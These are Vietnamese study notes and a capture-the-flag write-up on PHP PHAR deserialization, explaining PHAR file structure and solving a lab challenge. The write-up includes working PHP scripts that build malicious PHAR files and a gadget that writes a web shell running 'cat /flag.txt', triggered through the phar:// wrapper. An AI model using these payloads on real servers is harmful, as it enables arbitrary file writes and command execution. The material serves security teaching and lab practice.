**PHAR (PHP Archive)** là một loại file binary định dạng nén, thường để đóng gói nhiều file mã nguồn, thư viện thành một file duy nhất

![image](https://hackmd.io/_uploads/H1H9Cu7Oeg.png)
+) `Stub`: 
Mã PHP được thực thi đầu tiên khi file PHAR chạy. Nó giống việc xác định file khởi đầu (entry point - như hàm main của chương trình) của ứng dụng bên trong PHAR

`__HALT_COMPILER();` ở cuối đoạn mã

+) `Manifest`:
Chứa Metadata của PHAR file. Bao gồm tên file, kích thước, quyền truy cập, và các thông tin liên quan khác
Bản đồ giúp xác định vị trí và đặc điểm của mỗi file bên trong PHAR
![image](https://hackmd.io/_uploads/HJj7ycmuel.png)

-->Cứ chỗ nào có serialize, khi xử lý bắt buộc phải unserialize

+) `File Contents`:
Chứa toàn bộ đoạn mã nguồn PHP, thư viện, tài nguyên (như hình ảnh, file cấu hình) được đóng gói bên trong PHAR

+) `Signature`:
Là phần giúp bảo mật PHAR bằng cách đảm bảo tính toàn vẹn của file, ngăn chặn việc sửa đổi trái phép

Phần Manifest đóng vai trò **xử lý file** PHAR: đọc, ghi, thực thi, kiểm tra, hoặc bất kì hành động nào tương tác với file PHAR 
PHP < 8.0, Bất kỳ **hàm xử lý file** nào **tác động tới Phar File** đều **kích hoạt** việc **Deserialization**

```
copy
file
fileinode
filesize
is_executable
is_writable
readfile
touch
file_exists
fileatime
filemtime
filetype
is_file
lstat
rename
unlink
file_get_contents
file_get_contents
filectime
fileowner
fopen
is_link
mkdir
rmdir
file_put_contents
filegroup
fileperms
is_dir
is_readable
parse_ini_file
stat
```
Tham khảo:
`https://pentest-tools.com/blog/explot-phar-deserialzation-vulnerability`
`https://i.blackhat.com/us-18/Thu-August-9/us-18-Thomas-Its-A-PHP-Unserialzation-Vulnerability-Jim-But-Not-As-We-Know-It-wp.pdf`

Đoạn code tạo ra file PHAR với Manifest mặc định nếu ko set thì nó sẽ ko có?
```
<?php
class MaliciousClass{
    public function __destruct(){
        echo "Hacked by Harry!\n";
    }
}
$phar = new Phar('nonmalicious.phar');
$phar->addFromString('dummy.txt', 'This is a dummy file.');
$phar->setStub("<?php __HALT_COMPILER();?>");
```
![image](https://hackmd.io/_uploads/rk63EcN_gx.png)
![image](https://hackmd.io/_uploads/B1d0454Olg.png)
![image](https://hackmd.io/_uploads/HkrUHcVdee.png)



Giả sử đây là đoạn code tạo ra file PHAR:
```
<?php
class MaliciousClass{
    public function __destruct(){
        echo "Hacked by Harry!\n";
    }
}
$phar = new Phar('malicious.phar');
$phar->addFromString('dummy.txt', 'This is a dummy file.');
$phar->setMetadata(new MaliciousClass());
$phar->setStub("<?php __HALT_COMPILER();?>");
```

Đoạn mã trên sẽ thực hiện tạo PHAR độc hại. Class MaliciousClass sẽ được Serialization và được lưu vào phần Manifest (Metadata) của file PHAR
+)`Class MaliciousClass` có chứa Magic Method là `__destruct()`
+) `$phar = new Phar('malicious.phar');`
Sau đó chúng ta sẽ thực hiện tạo ra một file PHAR. Bởi vì PHAR là một Built-in function của PHP, nên mình sẽ chỉ cần gọi nó ra thôi. 
+) `$phar->addFromString('dummy.txt', 'This is a dummy file.');` 
Insert file dummy.txt với nội dung 'This is a dummy file.' vào trong phần File Contents của file PHAR
Đặt tên Phar là `malicious.phar` (.jpg, ... gì cũng được vì nó ko quan trọng đuôi file, nó chỉ quan tâm Header thôi)
+) `$phar->setStub("<?php __HALT_COMPILER();?>");`
Tạo ra Stub là Entry Point rỗng, ko làm gì cả
`__HALT_COMPILER()` là 1 Magic Method
-->Nếu dừng ở 3 bước này và chạy code, nó sẽ tạo ra một file PHAR với Manifest cực kì chuẩn (Manifest chính là bản đồ của file PHAR đấy)
Và khi chúng ta xử lý file PHAR, nó sẽ tự động Unserialize Manifest đó
Lợi dụng điều đó, Hacker tạo ra một Class nguy hiểm, và đưa nó vào trong Manifest của file PHAR
-->`$phar->setMetadata(new MaliciousClass());`
setMetadata sẽ tự động serialize giá trị truyền vào. Nên chỗ truyền vào phải là 1 Object
Lúc này Manifest của nó đã bị Overwrite từ 1 data chuẩn thành 1 data độc hại.
-->Khi xử lý file PHAR sẽ tự động kích hoạt Unserialize
![image](https://hackmd.io/_uploads/H1Pe154_eg.png)
PHP ko cho phép sử dụng Code để tạo ra file PHAR
-->`php --define phar.readonly=0 test.php`
`phar.readonly=0`: Thiết lập cấu hình PHP Interpreter để cho phép PHP được đọc và chỉnh sửa file PHAR. `--define` cho phép sửa đổi php.ini ngay từ trong php-cli luôn 
![image](https://hackmd.io/_uploads/HJ4rbqV_lx.png)

Sử dụng lệnh `file`, `strings`, `cat` trên Linux để quan sát nội dung của file PHAR malicious.phar
Bản chất PHAR file chỉ đơn thuần là 1 file nén (binary file). Và phần nội dung độc hại được lưu vào Manifest (metadata) của PHAR File
![image](https://hackmd.io/_uploads/S1wxM5Edll.png)

Minh hoạ cho việc xử lý file PHAR của lập trình viên. Cách thức nào, hay function nào để chúng ta có thể xử lý một file PHAR. Bởi vì file PHAR là một file đặc biệt (giống như file rar thì phải có WinRar ở máy thì mình mới xử lý được)
![image](https://hackmd.io/_uploads/Hkl1b54_lx.png)
Trong PHP, muốn xử lý file PHAR, thì ta phải sử dụng PHP Wrapper `phar://`

Từ phiên bản PHP 8.0 trở đi, PHP sẽ thực hiện unserialize Manifest khi gọi tới `Phar::getMetadata` hoặc `PharFileInfo::getMetadata`

```
<?php
class MaliciousClass{
    public function __destruct(){
        echo "Hacked by Hary!\n";
    }
}

$pharFile = 'malicious.phar';
if(file_exists($pharFile)){ //Hàm file_exists ko trigger unserialize
    $phar = new Phar($pharFile);
    $metadata = $phar->getMetadata(); //Trigger unserialize
    print_r($metadata);
}
```
![image](https://hackmd.io/_uploads/BkyADjN_xx.png)

```
<?php
class MaliciousClass{
    public function __destruct(){
        echo "Hacked by Harry!\n";
    }
}

$phar = new Phar('malicious.phas');
$phar->addFromString('dummy.txt', 'This is a dummy file.');
$phar->setMetadata(new MaliciousClass());
$phar->setStub("<?php __HALT_COMPILER();?>");
```

> Chall: File Checksum
> URL:https://battle.cookiearena.org/challenges/web/file-checksum

File index.php sẽ thực hiện gọi đến upload.php
![image](https://hackmd.io/_uploads/rJ_POFruex.png)

![image](https://hackmd.io/_uploads/H1Sj_KSOgg.png)
Nội dung file upload.php đại khái là sẽ kiểm tra xem file đó có phải file PHP hay ko, nếu có thì sẽ in ra là `File type not allowed!`,
Nếu ko sẽ tạo ra URL đến checksum đến file là `checksum.php?file=" . urlencode($filePath) . "'>checksum.php?file=" . htmlspecialchars($filePath)`. Tức đường dẫn sẽ có dạng là `/uploads..._$fileName` với `$fileName= basename($_FILES['file']['name']);`. Và sau đó gọi hàm `htmlspecialchars` để chặn Path Traversal
Rồi sau đó gọi đến file `checksum.php`
![image](https://hackmd.io/_uploads/H1dictHOel.png)
File checksum.php sẽ kiểm tra xem có biến _GET['file'], tức tham số `file` được truyền qua Method GET hay ko và kiểm tra xem file có tồn tại không trước khi tính toán MD5
Sau khi tính toán xong sẽ thực hiện khởi tạo Object LogFile với filename là checksum.log và fcontents là đường dẫn sau khi tính toán MD5
![image](https://hackmd.io/_uploads/SJuFjKSdge.png)
Sau khi tạo xong Object LogFile, nó sẽ gọi đến Method `__destruct()` để thực hiện gọi đến hàm `writeToFile()` và ghi nội dung vào file

Trên server có Class LogFile cho phép tạo một object 
![image](https://hackmd.io/_uploads/HkzZOYHdxx.png)

Ta tạo thử file sau và chạy trên máy ta (nhớ vào php.ini để tắt phar.readonly=Off)
![image](https://hackmd.io/_uploads/rkMwZYSOxg.png)
```
<?php
class LogFile {
    public $filename;
    public $fcontents;

    public function writeToFile() {
        if (!empty($this->filename) && !empty($this->fcontents)) {
           file_put_contents($this->filename, $this->fcontents . PHP_EOL, FILE_APPEND);
           echo "hehe";
        }
    }

    public function __destruct() {
        $this->writeToFile();
    }
}

$log = new LogFile();
$log->filename = 'hehe.php';
$log->fcontents = '<?php echo("hello");?>';

$phar = new Phar('please2.phar');
$phar->addFromString('dummy.txt', 'This is a dummy file.');
$phar->setMetadata($log);
$phar->setStub("<?php __HALT_COMPILER();?>");
```
Khi ta chạy file PHP trên, nó sé tạo ra một file hehe.php và ghi nội dung là `<?php echo("hello");?>` vào trong file đó. Và file này sẽ nằm cùng thư mục với thư mục htdocs
![image](https://hackmd.io/_uploads/ByLGzYSuxl.png)
Đồng thời nó cũng tạo file please2.phar, file này sẽ nằm cùng thư mục với file PHP đang chạy
![image](https://hackmd.io/_uploads/r1ClQKruex.png)
Và do khi đã tạo xong file `please2.phar`, Object `$log` đã ko còn được sử dụng nữa, nó sẽ gọi đến method `__destruct()`, và method `__destruct()` sẽ gọi đến hàm `writeToFile()` và thực hiện in hehe ra màn hình
![image](https://hackmd.io/_uploads/S1FKzKH_lx.png)

Ta có đoạn code khai thác sau:
```
<?php
class LogFile {
    public $filename;
    public $fcontents;

    public function writeToFile() {
        if (!empty($this->filename) && !empty($this->fcontents)) {
           //file_put_contents($this->filename, $this->fcontents . PHP_EOL, FILE_APPEND);
           //echo "hehe";
        }
    }

    public function __destruct() {
        $this->writeToFile();
    }
}

$log = new LogFile();
$log->filename = 'huhu.php';
$log->fcontents = '<?php echo("hello");?>';

$phar = new Phar('please3.phar');
$phar->addFromString('dummy.txt', 'This is a dummy file.');
$phar->setMetadata($log);
$phar->setStub("<?php __HALT_COMPILER();?>");
```
Đoạn code này sẽ thực hiện tạo ra một file please3.phar, file này có Manifest là một Object $log đã được serialize (do gọi hàm setMetadata($log))
Vậy nếu ta upload file phar này lên và vô tình có một hàm xử lý file tác động lên file phar này, nó sẽ lập tức deserialize Object và sau khi deserialize xong, nó sẽ huỷ Object và gọi đến Method `__destruct()` và thực hiện ghi fcontents vào trong filename. Lúc đó ta sẽ tạo ra được một filename ở trong cùng thư mục với file PHP đang chạy code

Thực hiện chạy file test.php
![image](https://hackmd.io/_uploads/HJtPNFSdlx.png)
Sau khi chạy xong ta có file phar `please3.phar`
![image](https://hackmd.io/_uploads/B1lqNYrOge.png)
Thực hiện upload file Phar này lên
![image](https://hackmd.io/_uploads/rJM3NYrdee.png)
Ấn vào link Checksum
![image](https://hackmd.io/_uploads/HyXT4KSdlg.png)
![image](https://hackmd.io/_uploads/SkWJrFHOxe.png)
Vì tồn tại `_GET['file']` và tồn tại `$filePath` nên nó sẽ thực hiện tạo ra đường dẫn ...
Ta để ý có hàm `isset` là hàm xử lý file, để kích hoạt được deserialize Object trong Manifest của file Phar, ta phải sử dụng PHP Wrapper là `phar://`
![image](https://hackmd.io/_uploads/SyXqBKHOxl.png)
Do `phar://....` có isset (tức file đó có tồn tại nội dung), nên nó sẽ kích hoạt deserialize Object LogFile và thực hiện tạo ra file `huhu.php` nằm cùng thư mục với file PHP chạy code (tức file checksum.php) với nội dung là `<?php echo("hello");?>`
![image](https://hackmd.io/_uploads/HkFIIYruee.png)
Lợi dụng điều đó, ta sẽ ghi vào file nội dung là đọc file /flag.txt
```
<?php
class LogFile {
    public $filename;
    public $fcontents;

    public function writeToFile() {
        if (!empty($this->filename) && !empty($this->fcontents)) {
           //file_put_contents($this->filename, $this->fcontents . PHP_EOL, FILE_APPEND);
           //echo "hehe";
        }
    }

    public function __destruct() {
        $this->writeToFile();
    }
}

$log = new LogFile();
$log->filename = 'haha.php';
$log->fcontents = '<?php system("cat /flag.txt");?>';

$phar = new Phar('please4.phar');
$phar->addFromString('dummy.txt', 'This is a dummy file.');
$phar->setMetadata($log);
$phar->setStub("<?php __HALT_COMPILER();?>");
```
![image](https://hackmd.io/_uploads/S1Z7vFrdgg.png)
![image](https://hackmd.io/_uploads/rJz4PtSule.png)
Kích hoạt deserialize
![image](https://hackmd.io/_uploads/r1WrDYBdge.png)
![image](https://hackmd.io/_uploads/r1-UDFSdgl.png)

-->flag: `CHH{Ph4r_D3Ser1alizAtiOn_7a51668625c0be213aae73d5d4593c64}`

Hành động đi tìm đúng vị trí chứa lỗ hổng -->**Gadget Chains**
Không phải tìm một phát được luôn, mà phải đi qua nhiều hàm, phương thức,..., ta phải kết hợp nhiều cái lại với nhau mới tìm được
Công cụ PHP GLC và JO serial tool PHP

**Portswigger's Challenges**
+) **Appretice**:
* Modifying serialized objects
+) **Practioner**:
* Modifying serialized data types
* Using application functionality to exploit insecure deserialization
* Arbitrary object injection in PHP
* Exploiting Java deserialization with Apache Commons
* Exploiting PHP deserialization with a pre-build gadget chain
* Exploiting Ruby deserialization using a documented gadget chain
+) **Expert**:
* Developing a custom gadget chain for Java deserialization
* Developing a custom gadget chain for PHP deserialization
* Using PHAR deserialization to deploy a custom gadget chain
